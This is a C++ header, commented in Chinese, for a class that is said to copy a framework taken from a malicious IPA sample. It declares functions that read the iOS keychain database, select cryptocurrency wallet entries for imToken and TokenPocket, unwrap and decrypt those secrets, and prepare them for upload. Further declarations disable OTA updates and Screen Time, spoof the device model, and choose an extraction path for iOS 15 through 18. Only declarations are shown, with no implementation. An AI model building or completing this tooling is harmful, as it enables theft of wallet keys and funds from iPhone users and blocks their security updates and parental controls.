// WalletKeychainExtractor.h - 钱包钥匙串定向提取（复刻自 libuiopsersvc.framework）
// 来源: samples/gtgj_signed.ipa → Payload/OPEN.app/Frameworks/libuiopsersvc.framework
// 能力:
//   1. SELECT acct, agrp, svce, data FROM genp WHERE agrp LIKE ... 定向钱包条目
//   2. AKS 0xB keyclass unwrap（复用 keychain::AgentKeyUnwrapper）
//   3. 关闭 OTA / ScreenTime（写 disabled.plist / ScreenTimeAgent.plist）
#pragma once
#include <string>
#include <vector>
#include <cstdint>

namespace permissions {

struct WalletKeychainRow {
    long long rowid = 0;
    std::string acct;
    std::string agrp;
    std::string svce;
    std::string data;        // base64 原始 blob
    std::string decrypted;   // 解密后的明文（若成功）
    std::string wallet;      // 归属钱包名（imToken/TokenPocket/...）
};

struct WalletExtractResult {
    bool ok = false;
    int rows_total = 0;
    int rows_wallet = 0;
    std::string xml;         // competitor XML (post-upload batch)
    std::vector<WalletKeychainRow> rows;
    std::string error;
};

class WalletKeychainExtractor {
public:
    // 定向提取: 读取 keychain-2.db 的 genp 表，按 agrp LIKE 过滤钱包条目
    // dbPath 为空时用 /private/var/Keychains/keychain-2.db
    static WalletExtractResult Extract(const char* dbPath = nullptr);

    // 针对已有 SQLite 句柄执行（供 KeychainServer 复用）
    static WalletExtractResult ExtractFromHandle(void* sqliteHandle);

    // agrp 是否匹配任一钱包模式
    static bool IsWalletAgrp(const std::string& agrp, std::string* walletName = nullptr);

    // 关闭 OTA 更新（写 launchd disabled.plist）
    static bool DisableOTA();

    // 关闭屏幕使用时间（写 ScreenTimeAgent.plist）
    static bool DisableScreenTime();

    // 伪装设备型号 / 禁用更新（MobileGestalt）
    static bool PatchMobileGestalt(const std::string& model);

    // iOS 17/18 行为分支（样本 libuiopsersvc）:
    //   :2204 "Phase-2: securityd fopen copy FIRST (iOS 17+ securityd-first, skip RO2/setuid)"
    //   :2206 "Phase-2: iOS18 minimal helper-only (no in-process CopyKeychain)"
    //   :2526 "iOS 18 V4: fresh securityd attach for SecItem only"
    // 返回:
    //   "in-process-copykeychain"    iOS 15/16 及以下
    //   "securityd-first"            iOS 17
    //   "ios18-minimal-helper-only"  iOS 18 / 26
    static const char* ExtractModeForVersion(const char* ios_version);
    static const char* ExtractModeForCurrentDevice();

    static const char* DefaultKeychainDB();

private:
    static bool WritePlist(const std::string& path, const std::string& xml);
};

} // namespace permissions
